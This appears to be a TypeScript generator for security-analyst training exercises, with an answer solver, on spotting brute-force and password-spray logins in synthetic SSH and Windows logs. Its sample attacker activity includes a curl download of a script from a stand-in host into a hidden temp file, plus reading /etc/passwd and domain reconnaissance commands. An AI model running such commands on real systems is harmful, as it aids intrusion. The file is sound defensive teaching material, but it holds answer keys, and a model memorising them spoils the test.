/**
 * SIEM 1: authentication attack (brute force or password spray) followed by a success. Linux auth.log or a Windows
 * 4624/4625 SIEM table; a second exhibit shows post-authentication activity (local time with a labeled offset at L3).
 */
import { DIFFICULTY, LEGACY_LOG_CAP } from '../../difficulty';
import { bestContainment, classifyAction, type ActionId } from '../../rules/ir';
import { byTime, cells, sshLine } from '../../engines/log';
import { DOC_NETS, FIRST, LAST, PRIVATE_NETS, distinct, publicIp, username } from '../../engines/pools';
import { dt, drawBaseTime, hms, iso, parseIso, SEC, MIN } from '../../engines/time';
import { joinList, table } from '../../text';
import { choiceByLabel, optionByText } from '../../solverView';
import type { CoreFacts, Level, PbqSegment, PbqTemplate, SolverResult, SolverView } from '../../types';
import { ev, linesWhere, rowsTask, single, multi, type Opt } from '../helpers';
import type { Streams } from '../../rng';

type Os = 'linux' | 'windows';
interface Src { ip: string; kind: 'attacker' | 'fp' | 'normal'; user: string }
interface Facts {
  os: Os; variant: 'bruteforce' | 'spray'; org: string; host: string; base: number; attacker: string; decoyIp: string;
  targets: string[]; victim: string; fps: Src[]; normals: Src[]; offset: number; level: Level;
}

/** Admin-looking but routine commands run by a non-compromised user (L2+), so suspicious wording alone does not decide. */
const LOOKALIKE = { linux: ['sudo systemctl restart nginx', 'id'], windows: ['ipconfig /all', 'whoami'] };
const ACT = {
  linux: { bad: ['sudo -l', 'cat /etc/passwd', 'crontab -l', 'curl -s http://files-share.test/u.sh -o /tmp/.u', 'id'], good: ['git pull origin main', 'systemctl status nginx', 'df -h', 'tail -n 50 /var/log/nginx/error.log', 'vim /etc/app/app.conf'] },
  windows: { bad: ['whoami /all', 'net group "Domain Admins" /domain', 'nltest /dclist:', 'net user /domain', 'quser'], good: ['OUTLOOK.EXE', 'Teams.exe', 'EXCEL.EXE Q3-forecast.xlsx', 'chrome.exe', 'WINWORD.EXE'] },
};
/** Generic names sprayed at a Linux host that have no local account there: sshd logs "Failed password for invalid user". */
const INVALID = new Set(['admin', 'ubuntu', 'oracle', 'test', 'backup']);
const INTROS = [
  'The SOC received a SIEM alert for excessive authentication failures against %HOST%.',
  'A correlation rule flagged repeated logon failures on %HOST% during business hours.',
  'An analyst escalated a burst of failed logons on %HOST% for review.',
  'Your on-call shift starts with an authentication anomaly alert on %HOST%.',
];
const CONTEXTS = [
  '%ORG% hosts customer-facing services on this system, so an account takeover would be reportable.',
  '%ORG% recently moved remote staff onto this system, and failed logons are common after password resets.',
  '%ORG% has a change freeze this week, so any new privileged activity is unexpected.',
];
const CLASS_CHOICES = [{ id: 'c-tp', text: 'True positive: malicious' }, { id: 'c-fp', text: 'False positive: benign failures' }, { id: 'c-ok', text: 'Not flagged: no failures' }];
const TITLES = ['Authentication anomaly on %HOST%', 'Repeated logon failures on %HOST%', 'Suspicious sign-ins to %HOST%', 'Logon burst on %HOST%'];

function drawFacts(r: Streams, level: Level, core?: CoreFacts): Facts {
  const f = r.facts;
  const k = DIFFICULTY[level];
  const os: Os = f.chance(0.5) ? 'linux' : 'windows';
  const variant = f.chance(0.5) ? 'bruteforce' : 'spray';
  const net = core ? core.internalNet.replace(/\.0\/24$/, '') : f.pick(PRIVATE_NETS);
  const ipPool = distinct(8, () => `${net}.${f.int(10, 250)}`);
  const users = distinct(10, () => username(f)).filter((u) => u !== core?.users[0].name).slice(0, 9);
  const nFp = f.int(k.falsePositives[0], k.falsePositives[1]);
  const fps: Src[] = Array.from({ length: nFp }, (_, i) => ({ ip: ipPool[i], kind: 'fp' as const, user: users[i] }));
  const normals: Src[] = [0, 1, 2].map((i) => ({ ip: ipPool[4 + i], kind: 'normal' as const, user: users[4 + i] }));
  const nets = f.shuffle(DOC_NETS);
  const attacker = core?.actorIp ?? publicIp(f, nets[0]);
  const decoyIp = core?.actorIp2 ?? publicIp(f, nets[1]);
  const generic = os === 'linux' ? ['root', 'admin', 'ubuntu', 'oracle', 'test', 'backup'] : ['administrator', 'admin', 'svc_backup', 'helpdesk', 'scanner', 'guest'];
  const victim = core?.users[0].name ?? users[7];
  const targets = variant === 'bruteforce' ? [victim] : f.shuffle([...f.sample(generic, f.int(3, 5)), victim, users[8]]);
  return {
    os, variant, org: core?.org ?? f.pick(['Calder Freight', 'Hollis Manufacturing', 'Pinecrest University', 'Meridian Retail Group']),
    host: os === 'linux' ? `${f.pick(['app', 'web', 'jump', 'vpn'])}-${String(f.int(1, 9)).padStart(2, '0')}` : core?.dc.host ?? `SRV-RDS-0${f.int(1, 9)}`,
    base: core?.baseTime ?? drawBaseTime(f), attacker, decoyIp, targets, victim, fps, normals,
    offset: level === 3 ? f.pick([120, -300, 60, 330, -240]) : 0, level,
  };
}

interface Line { t: number; seq: number; ok: boolean; user: string; ip: string; method?: 'password' | 'publickey'; logon?: number }

function build(fa: Facts, r: Streams, level: Level): PbqSegment {
  const k = DIFFICULTY[level];
  const n = r.noise;
  let seq = 0;
  const L: Line[] = [];
  // Attack burst.
  let t = fa.base;
  const attempts = fa.variant === 'bruteforce' ? Array.from({ length: k.tasks[0] + 3 }, () => fa.victim) : fa.targets.filter((u) => u !== fa.victim).concat([]);
  for (const u of attempts) { t += (fa.variant === 'bruteforce' ? n.int(2, 4) : n.int(6, 15)) * SEC; L.push({ t, seq: seq++, ok: false, user: u, ip: fa.attacker }); }
  if (fa.variant === 'spray') { t += n.int(6, 15) * SEC; }
  t += n.int(2, 5) * SEC;
  const success = t;
  L.push({ t, seq: seq++, ok: true, user: fa.victim, ip: fa.attacker });
  // False positives: 1-2 failures then a success, internal.
  for (const s of fa.fps) {
    let ft = fa.base + n.int(-35, 35) * MIN + n.int(0, 59) * SEC;
    for (let i = n.int(1, 2); i > 0; i--) { L.push({ t: ft, seq: seq++, ok: false, user: s.user, ip: s.ip }); ft += n.int(4, 20) * SEC; }
    L.push({ t: ft, seq: seq++, ok: true, user: s.user, ip: s.ip });
  }
  // One remote staff sign-in from an external address with no failures, so "external" alone does not decide the source.
  L.push({ t: fa.base + n.int(-40, 40) * MIN + n.int(0, 59) * SEC, seq: seq++, ok: true, user: fa.normals[1].user, ip: fa.decoyIp, method: 'publickey', logon: 10 });
  // Normal successful logons as noise.
  const room = LEGACY_LOG_CAP[level] - L.length;
  const nNoise = n.int(Math.min(room, Math.max(k.noise[0], 9 - L.length)), Math.min(room, Math.max(k.noise[1], 9 - L.length)));
  for (let i = 0; i < nNoise; i++) {
    const s = fa.normals[i % fa.normals.length];
    L.push({ t: fa.base + n.int(-40, 40) * MIN + n.int(0, 59) * SEC, seq: seq++, ok: true, user: s.user, ip: s.ip, method: fa.os === 'linux' && n.chance(0.4) ? 'publickey' : 'password', logon: n.pick([3, 3, 10]) });
  }
  L.sort(byTime);

  const lines = fa.os === 'linux'
    ? L.map((l) => sshLine(l.t, fa.host, 1000 + (l.t / 1000) % 8000 | 0, l.ok, INVALID.has(l.user) ? `invalid user ${l.user}` : l.user, l.ip, 40000 + (l.seq * 37) % 20000, l.method ?? 'password'))
    : table(['_time', 'host', 'EventCode', 'Account_Name', 'Source_Network_Address', 'Logon_Type'],
      L.map((l) => [dt(l.t), fa.host, l.ok ? '4624' : '4625', l.user, l.ip, String(l.ip === fa.attacker || l.logon === undefined ? (fa.os === 'windows' ? 10 : 3) : l.logon)])).slice(0);
  const head = fa.os === 'windows' ? 2 : 0; // table header + rule lines
  const A = { id: 'A', kind: fa.os === 'linux' ? 'log' as const : 'table' as const, title: fa.os === 'linux' ? `sshd entries from /var/log/auth.log on ${fa.host} (times UTC)` : `SIEM search: EventCode IN (4624, 4625) host=${fa.host} (times UTC)`, source: fa.os === 'linux' ? 'Linux auth.log' : 'Splunk-style SIEM table', lines };
  const lineOf = (pred: (l: Line) => boolean) => L.flatMap((l, i) => (pred(l) ? [i + 1 + head] : []));

  // Exhibit B: post-authentication activity.
  const off = fa.offset;
  const acts = ACT[fa.os];
  const B: { t: number; seq: number; user: string; act: string; bad: boolean }[] = [];
  let bt = success + n.int(20, 60) * SEC;
  const badActs = n.sample(acts.bad, 3);
  badActs.forEach((a) => { B.push({ t: bt, seq: seq++, user: fa.victim, act: a, bad: true }); bt += n.int(15, 90) * SEC; });
  if (level >= 2) B.push({ t: success - n.int(50, 120) * MIN - n.int(0, 59) * SEC, seq: seq++, user: fa.victim, act: n.pick(acts.good), bad: false });
  // Own seconds for benign rows, so they do not share the base time's seconds (a pattern the bad rows would break).
  for (let i = 0; i < 3; i++) B.push({ t: fa.base + n.int(-30, 40) * MIN + n.int(0, 59) * SEC, seq: seq++, user: fa.normals[i].user, act: i === 2 && level >= 2 ? n.pick(LOOKALIKE[fa.os].filter((x) => !badActs.includes(x))) : n.pick(acts.good), bad: false });
  B.sort(byTime);
  const fmtT = (x: number) => (off ? iso(x, off) : dt(x));
  const bLines = table(['time', 'host', 'user', 'activity'], B.map((b) => [fmtT(b.t), fa.host, b.user, b.act]));
  const zone = off ? `local time, UTC${off > 0 ? '+' : '-'}${String(Math.floor(Math.abs(off) / 60)).padStart(2, '0')}:${String(Math.abs(off) % 60).padStart(2, '0')}` : 'times UTC';
  const Bart = { id: 'B', kind: 'table' as const, title: `${fa.os === 'linux' ? 'Shell audit (auditd) summary' : 'EDR process timeline'} for ${fa.host} (${zone})`, source: fa.os === 'linux' ? 'auditd' : 'EDR console', lines: bLines };
  const bLine = (pred: (b: (typeof B)[number]) => boolean) => B.flatMap((b, i) => (pred(b) ? [i + 3] : []));

  const o = r.order;
  const tag = { topic: 'siem' as const, exhibitRefs: ['A'] };
  const attackLines = lineOf((l) => l.ip === fa.attacker);
  const successLine = lineOf((l) => l.ip === fa.attacker && l.ok);
  const fpIp = fa.fps[0]?.ip;
  const tasks = [];

  // 1. attacking source
  const ipOpts: Opt[] = [
    { id: 'ip-att', text: fa.attacker, why: `Correct: ${fa.attacker} produced the burst of failures and then the successful logon for ${fa.victim}.` },
    fpIp ? { id: 'ip-fp', text: fpIp, why: `${fpIp} is internal and shows only ${fa.fps[0].user} mistyping a password before signing in, a false positive.` } : { id: 'ip-fp', text: fa.normals[1].ip, why: `${fa.normals[1].ip} only shows successful logons by ${fa.normals[1].user}, ordinary activity.` },
    { id: 'ip-norm', text: fa.normals[0].ip, why: `${fa.normals[0].ip} is the internal workstation of ${fa.normals[0].user} with clean successful logons.` },
    { id: 'ip-decoy', text: fa.decoyIp, why: `${fa.decoyIp} is external, but it shows one successful ${fa.os === 'linux' ? 'key-based ' : ''}logon by ${fa.normals[1].user} with no failures: ordinary remote access, not an attack.` },
  ];
  tasks.push(single({ ...tag, id: 'src', concept: 'brute-force-success', prompt: `Based on Exhibit A, which source IP address is responsible for the attack against ${fa.host}?`, options: ipOpts, correct: 'ip-att',
    reason: `${fa.attacker} generated the failed attempts and then succeeded as ${fa.victim}. Many failures followed by a success from the same source is the pattern of guessed credentials.`,
    takeaway: 'Group failures by source address, then look for a success from that same source.',
    hints: ['Group the failures in Exhibit A by source address.', 'Which source has both failures and a later success?'],
    evidence: [ev('A', attackLines)], plausible: ['ip-decoy'] }, o));

  // 2. technique
  const spray = fa.variant === 'spray';
  const tOpts: Opt[] = [
    { id: 'tech-spray', text: 'Password spraying across many accounts', why: spray ? `Correct: ${fa.attacker} tried ${attempts.length} different accounts once each, which tends to stay under account-lockout thresholds.` : `Spraying tries many accounts a few times each; here one account (${fa.victim}) was tried repeatedly.` },
    { id: 'tech-brute', text: 'Brute-force guessing against one account', why: spray ? `Brute force hammers one account; here each failure names a different account.` : `Correct: ${attempts.length} rapid failures all name ${fa.victim} before the success.` },
    fa.os === 'windows'
      ? { id: 'tech-pth', text: 'Pass-the-hash with a stolen NTLM hash', why: 'Pass-the-hash produces successful network logons without a run of password failures before them.' }
      : { id: 'tech-key', text: 'Reuse of a stolen SSH private key', why: 'A stolen key would show "Accepted publickey" with no password failures before it.' },
    fa.os === 'windows'
      ? { id: 'tech-kerb', text: 'Kerberoasting of service account tickets', why: 'Kerberoasting shows up as service ticket requests (4769), not as 4625 logon failures.' }
      : { id: 'tech-dict', text: 'Exploitation of an sshd vulnerability', why: 'An sshd exploit would not need dozens of password failures or end in a normal password login.' },
  ];
  tasks.push(single({ ...tag, id: 'tech', concept: spray ? 'password-spray' : 'brute-force-success', prompt: 'Which technique best describes the activity from the attacking source in Exhibit A?', options: tOpts, correct: spray ? 'tech-spray' : 'tech-brute',
    reason: spray ? `The attacking source tried ${attempts.length} different usernames with one attempt each before one succeeded. Few attempts per account across many accounts is password spraying.` : `Every failure from the attacking source names the same account, ${fa.victim}, in quick succession. Many attempts against one account is brute-force password guessing.`,
    takeaway: 'Many accounts, few tries each: spraying. One account, many tries: brute force.',
    hints: ['Look at the account names on the attacking source\u2019s failures.', 'Count attempts per account, not just the total.'],
    evidence: [ev('A', attackLines)], plausible: [spray ? 'tech-brute' : 'tech-spray'] }, o));

  // 3. compromised account
  // Spray: one failed target plus the remote user with a clean external logon, who also has rows in Exhibit B, so the
  // compromised account is not the only option that Exhibit B names.
  const others = spray ? [fa.targets.filter((u) => u !== fa.victim)[0], fa.normals[1].user] : [fa.normals[1].user, fa.normals[2].user];
  const fpUser = fa.fps[0]?.user ?? fa.normals[0].user;
  const aOpts: Opt[] = [
    { id: 'acct-v', text: fa.victim, why: `Correct: the only successful logon from ${fa.attacker} is for ${fa.victim}.` },
    { id: 'acct-o1', text: others[0], why: spray ? `${others[0]} was targeted by the spray but its attempt failed.` : `${others[0]} has only successful logons, none of them from ${fa.attacker}.` },
    { id: 'acct-o2', text: others[1], why: spray ? `${others[1]} signed in from the external address ${fa.decoyIp} with no failures before it: ordinary remote access, not the attacking source.` : `${others[1]} never fails a logon and never signs in from ${fa.attacker}.` },
    { id: 'acct-fp', text: fpUser, why: `${fpUser} signed in from an internal address${fa.fps[0] ? ' after a typo' : ''}, not from the attacking source.` },
  ];
  tasks.push(single({ ...tag, id: 'acct', concept: 'brute-force-success', prompt: `Which account should be treated as compromised?`, options: aOpts, correct: 'acct-v',
    reason: `${fa.victim} is the account in the successful logon from ${fa.attacker}. Accounts that were only tried and failed are targeted, not compromised.`,
    takeaway: 'Targeted is not compromised: look for the success.',
    hints: ['Find the successful logons in Exhibit A.', 'Which success shares its source with the failures?'],
    evidence: [ev('A', successLine)] }, o));

  // 4. next step (rule table)
  const cands: ActionId[] = ['disable-account', 'monitor', 'reimage', 'segment-site'];
  const verdict = bestContainment(cands, { activeThreat: true });
  const nText: Record<string, string> = {
    // Role words, not names: naming the account and address here would answer the source and account tasks.
    'disable-account': 'Disable the compromised account and block the attacking source',
    monitor: `Leave the attacker\u2019s session open and monitor ${fa.host} for more activity`,
    reimage: `Reimage ${fa.host} from the gold image before collecting any evidence`,
    'segment-site': 'Disconnect the whole office network from the internet until further notice',
  };
  const nWhy: Record<string, string> = {
    'disable-account': `Correct (containment): it cuts off the stolen credentials and the live session with minimal disruption (IR-4, IR-5).`,
    monitor: 'Violates IR-4: the attacker holds working credentials and is active, so monitoring alone lets the intrusion continue.',
    reimage: 'Violates IR-3: reimaging destroys volatile evidence and skips containment of the stolen credentials.',
    'segment-site': 'Violates IR-5: cutting a whole site off is far more disruptive than disabling one account and blocking one address.',
  };
  tasks.push(single({ ...tag, id: 'next', concept: 'alert-priority', prompt: `The attacker\u2019s session is still active. What should the analyst do first?`,
    options: cands.map((c) => ({ id: `act-${c}`, text: nText[c], why: nWhy[c] })), correct: `act-${verdict.best}`, rules: ['IR-4', 'IR-5', 'IR-3'],
    reason: `Disabling ${fa.victim} and blocking ${fa.attacker} contains the intrusion without wider disruption. Containment comes before eradication and recovery, and volatile evidence on ${fa.host} is preserved.`,
    takeaway: 'Contain stolen credentials first: disable the account and block the source.',
    hints: ['Which phase of the IR lifecycle are you in?', 'Pick the least disruptive action that fully stops the active session.'],
    evidence: [ev('A', successLine)] }, o));

  // 5. access time (UTC)
  const firstFail = L.find((l) => l.ip === fa.attacker)!.t;
  const firstBad = B.find((b) => b.bad)!.t;
  const lastFail = L.filter((l) => l.ip === fa.attacker && !l.ok).pop()!.t;
  const tOpts2: Opt[] = [
    { id: 'tm-ok', text: `${hms(success)} UTC`, why: `Correct: the successful logon from ${fa.attacker} at ${hms(success)} UTC is when unauthorized access began.` },
    { id: 'tm-first', text: `${hms(firstFail)} UTC`, why: `${hms(firstFail)} is the first failed attempt; the attacker had no access yet.` },
    { id: 'tm-bad', text: `${hms(firstBad)} UTC`, why: `${hms(firstBad)} UTC is the first post-logon command, after access had already begun.` },
    off
      ? { id: 'tm-local', text: `${hms(success + off * MIN)} UTC`, why: `${hms(success + off * MIN)} is the success time shifted by the UTC offset; Exhibit A is already in UTC.` }
      : { id: 'tm-local', text: `${hms(lastFail)} UTC`, why: `${hms(lastFail)} UTC is the attacker\u2019s last failed attempt; that logon was refused.` },
  ];
  tasks.push(single({ ...tag, id: 'time', concept: off ? 'time-normalization' : 'log-correlation', exhibitRefs: ['A', 'B'], prompt: 'At what time (UTC) did the attacker first gain access?', options: tOpts2, correct: 'tm-ok',
    reason: `Access begins with the first successful logon from the attacking source, at ${hms(success)} UTC. Earlier failures are attempts, and later commands happen after access${off ? '; Exhibit B is in local time and must be converted' : ''}.`,
    takeaway: off ? 'Normalize every timestamp to UTC before building the timeline.' : 'The first success from the attacking source starts the incident timeline.',
    hints: ['Check the time zone in each exhibit title.', 'Access starts at a success, not at the first attempt.'],
    evidence: [ev('A', successLine)], plausible: off ? ['tm-local'] : ['tm-first'] }, o));

  // 6. classify sources (dropdown)
  const rowsSrc: Src[] = [{ ip: fa.attacker, kind: 'attacker', user: fa.victim }, ...fa.fps, fa.normals[0]];
  const choices = CLASS_CHOICES;
  const cOf = (s: Src) => (s.kind === 'attacker' ? 'c-tp' : s.kind === 'fp' ? 'c-fp' : 'c-ok');
  tasks.push(rowsTask('dropdown', { ...tag, id: 'class', concept: 'false-positive-triage', prompt: 'The failed-logon rule flags every source with at least one failure in Exhibit A. Classify each source address.', choices,
    rows: rowsSrc.map((s, i) => ({ id: `row-${i}`, label: s.ip, correct: cOf(s), why: s.kind === 'attacker' ? `${s.ip}: repeated failures then a success from an external source, a true positive.` : s.kind === 'fp' ? `${s.ip}: ${s.user} mistyped a password from an internal address and then signed in, a benign false positive.` : `${s.ip}: only successful logons by ${s.user}, so the rule never fires on it.` })),
    reason: `Only ${fa.attacker} combines a run of failures with a success from outside the network. ${fa.fps.length ? `The internal ${fa.fps.length === 1 ? 'source with a few failures is a user mistyping' : 'sources with a few failures are users mistyping'} a password.` : 'The other sources only show successful logons.'}`,
    takeaway: 'Failures alone do not make a true positive; context and the success decide.',
    hints: ['For each address, count failures and successes in Exhibit A.', 'Is the source internal or external, and does it target one user or many?'],
    // Every classified source's lines, so the rows answered "not flagged" are supported too.
    evidence: [ev('A', lineOf((l) => !l.ok || l.ip === fa.attacker || rowsSrc.some((s) => s.ip === l.ip)))], plausible: fa.fps.length ? ['c-ok'] : undefined }, o));

  // 7. post-access activity (multi)
  const mOpts: Opt[] = B.map((b, i) => ({ id: `b-${i}`, text: `${fmtT(b.t)} ${b.user}: ${b.act}`, why: b.bad ? `Correct: ${b.user} ran \u201c${b.act}\u201d at ${fmtT(b.t)}, after the attacker\u2019s logon at ${hms(success)} UTC.` : b.user === fa.victim ? `${fmtT(b.t)} is before the compromise, so \u201c${b.act}\u201d was the legitimate user.` : `${b.user} is not the compromised account and has no logon from the attacking source, so \u201c${b.act}\u201d is that user\u2019s own activity.` }));
  const correctB = B.flatMap((b, i) => (b.bad ? [`b-${i}`] : []));
  tasks.push(multi({ ...tag, id: 'post', exhibitRefs: ['A', 'B'], concept: off ? 'time-normalization' : 'log-correlation', prompt: `Which entries in Exhibit B are the attacker\u2019s activity after gaining access? Select ${correctB.length}.`, options: mOpts, correct: correctB,
    reason: `The attacker controls ${fa.victim} from ${hms(success)} UTC onward, so ${fa.victim}\u2019s commands after that time are the attacker\u2019s. ${level >= 2 ? `${fa.victim}\u2019s earlier activity is the real user. ` : ''}Other users\u2019 entries are unrelated.`,
    takeaway: 'Follow the compromised account forward in time from the first success.',
    hints: ['Find the compromised account\u2019s rows in Exhibit B.', off ? 'Convert Exhibit B times to UTC before comparing with the logon time.' : 'Compare each row\u2019s time with the successful logon time.'],
    evidence: [ev('B', bLine((b) => b.bad))], plausible: level >= 2 ? [`b-${B.findIndex((b) => !b.bad && b.user === fa.victim)}`] : undefined }, o));

  const ph = r.phrase;
  const sub = (s: string) => s.replace(/%HOST%/g, fa.host).replace(/%ORG%/g, fa.org);
  return {
    templateId: 'siem-auth', title: sub(ph.pick(TITLES)), intro: sub(ph.pick(INTROS)), context: sub(ph.pick(CONTEXTS)),
    variant: `${fa.variant}-${fa.os}`, artifacts: [A, Bart], tasks,
    walkthrough: [
      { text: `Start with Exhibit A and group failures by source. ${fa.attacker} stands out with ${attempts.length} failures in seconds.`, evidenceRefs: [ev('A', attackLines)] },
      { text: `The success for ${fa.victim} from the same source at ${hms(success)} UTC is the key line: access, not just an attempt.`, evidenceRefs: [ev('A', successLine)] },
      { text: fa.fps.length ? `Ignore ${joinList(fa.fps.map((s) => s.ip))}: internal users mistyping before a normal sign-in (false positives).` : 'The remaining sources only show successful internal logons; ignore them.', evidenceRefs: fa.fps.length ? [ev('A', lineOf((l) => l.ip !== fa.attacker && !l.ok))] : undefined },
      { text: `Pivot to Exhibit B${off ? ' after converting its local times to UTC' : ''} and follow ${fa.victim} forward from the success.`, evidenceRefs: [ev('B', bLine((b) => b.bad))] },
      { text: 'Candidates lose points by picking the first failure as the access time, or by reimaging before containing the stolen account.' },
    ],
    meta: { falsePositives: fa.fps.length, mixedFormat: off !== 0 },
    fingerprint: [`siem-auth:${fa.variant}`, fa.host, fa.attacker, fa.victim],
  };
}

/* ---------- independent solver: parses exhibit text only ---------- */
function solve(seg: SolverView): SolverResult {
  const problems: string[] = [];
  const A = seg.artifacts.find((a) => a.id === 'A')!;
  const B = seg.artifacts.find((a) => a.id === 'B')!;
  type P = { line: number; ok: boolean; user: string; ip: string; t: number };
  const parsed: P[] = [];
  A.lines.forEach((l, i) => {
    let m = /^(\w{3}) +(\d+) (\d\d:\d\d:\d\d) \S+ sshd\[\d+\]: (Accepted|Failed) \w+ for (?:invalid user )?(\S+) from (\S+) port/.exec(l);
    if (m) { parsed.push({ line: i + 1, ok: m[4] === 'Accepted', user: m[5], ip: m[6], t: Date.UTC(2025, 0, 1, ...m[3].split(':').map(Number) as [number, number, number]) + Number(m[2]) * 86_400_000 + ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'].indexOf(m[1]) * 40 * 86_400_000 }); return; }
    const c = cells(l);
    if (c.length === 6 && /^\d{4}-/.test(c[0])) parsed.push({ line: i + 1, ok: c[2] === '4624', user: c[3], ip: c[4], t: parseIso(c[0])! });
  });
  const isPriv = (ip: string) => /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(ip);
  const fails = new Map<string, P[]>();
  for (const p of parsed) if (!p.ok) fails.set(p.ip, [...(fails.get(p.ip) ?? []), p]);
  const attacker = [...fails.entries()].filter(([ip, f]) => !isPriv(ip) && f.length >= 3 && parsed.some((p) => p.ok && p.ip === ip && p.t > f[0].t)).map(([ip]) => ip);
  if (attacker.length !== 1) return { keys: {}, problems: [`expected one attacking source, found ${attacker.length}`] };
  const att = attacker[0];
  const succ = parsed.find((p) => p.ok && p.ip === att)!;
  const attFails = fails.get(att)!;
  const accounts = new Set(attFails.map((f) => f.user));
  const spray = accounts.size >= 3;
  const keys: SolverResult['keys'] = {};
  const byText = (taskId: string, text: string) => {
    const t = seg.tasks.find((x) => x.id === taskId);
    const id = optionByText(t, text);
    if (t && !id) problems.push(`${taskId}: no option "${text}"`);
    return id;
  };
  const id1 = byText('src', att); if (id1) keys.src = { ids: [id1] };
  // Many accounts with one try each reads as spraying; one account tried repeatedly as brute force.
  const techT = seg.tasks.find((x) => x.id === 'tech');
  const techO = techT?.options.filter((o) => (spray ? /^Password spraying\b/i : /^Brute-force guessing against one account/i).test(o.text)) ?? [];
  if (techT && techO.length === 1) keys.tech = { ids: [techO[0].id] }; else if (techT) problems.push('tech: no single matching technique');
  const id3 = byText('acct', succ.user); if (id3) keys.acct = { ids: [id3] };
  // Read each action's wording, then let the IR rule table pick the one acceptable first step.
  const nextT = seg.tasks.find((x) => x.id === 'next');
  if (nextT) {
    const acts = nextT.options.map((o) => ({ id: o.id, a: classifyAction(o.text) }));
    if (acts.some((x) => !x.a)) problems.push('next: an option does not read as a known action');
    const v = bestContainment(acts.flatMap((x) => (x.a ? [x.a] : [])), { activeThreat: true });
    const hit = acts.filter((x) => x.a === v.best);
    if (v.best && hit.length === 1) keys.next = { ids: [hit[0].id] }; else problems.push('next: rules do not give exactly one answer');
  }
  const succHms = A.kind === 'log' ? A.lines[succ.line - 1].slice(7, 15) : hms(succ.t);
  const id5 = byText('time', `${succHms} UTC`); if (id5) keys.time = { ids: [id5] };
  const cls = seg.tasks.find((x) => x.id === 'class')!;
  // Rule stated in the prompt: a source with failures is flagged; it is a true positive only with the attack pattern.
  keys.class = { rows: Object.fromEntries((cls.rows ?? []).map((row) => {
    const ip = row.label;
    const f = fails.get(ip)?.length ?? 0;
    const label = ip === att ? CLASS_CHOICES[0].text : f > 0 ? CLASS_CHOICES[1].text : CLASS_CHOICES[2].text;
    return [row.id, choiceByLabel(cls, label) ?? '?'];
  })) };
  // Exhibit B: rows of the compromised user at or after the success time.
  const post = seg.tasks.find((x) => x.id === 'post')!;
  const succUtc = A.kind === 'log' ? null : succ.t;
  const bRows = B.lines.slice(2).map((l) => cells(l));
  const ids: string[] = [];
  bRows.forEach((c, i) => {
    const t = parseIso(c[0]);
    if (t === null) { problems.push(`B row ${i + 1} has no parsable time`); return; }
    const opt = post.options.find((o) => o.text === `${c[0]} ${c[2]}: ${c[3]}`);
    if (!opt) { problems.push(`post: no option for B row ${i + 1}`); return; }
    const succT = succUtc ?? (() => { const [h, m, s] = succHms.split(':').map(Number); const d = new Date(t); return Date.UTC(d.getUTCFullYear(), d.getUTCMonth(), d.getUTCDate(), h, m, s); })();
    if (c[2] === succ.user && t >= succT) ids.push(opt.id);
  });
  keys.post = { ids };
  return { keys, problems };
}

export const authAttack: PbqTemplate<Facts> = {
  id: 'siem-auth', version: 6, topic: 'siem', domain: 'Security Operations', name: 'Brute force or password spray, then success',
  concepts: ['brute-force-success', 'password-spray', 'false-positive-triage', 'log-correlation', 'time-normalization', 'alert-priority'],
  variants: ['bruteforce-linux', 'bruteforce-windows', 'spray-linux', 'spray-windows'],
  provides: ['compromised-account', 'attacker-ip'], accepts: ['phish-credentials'],
  drawFacts, build, solve,
};
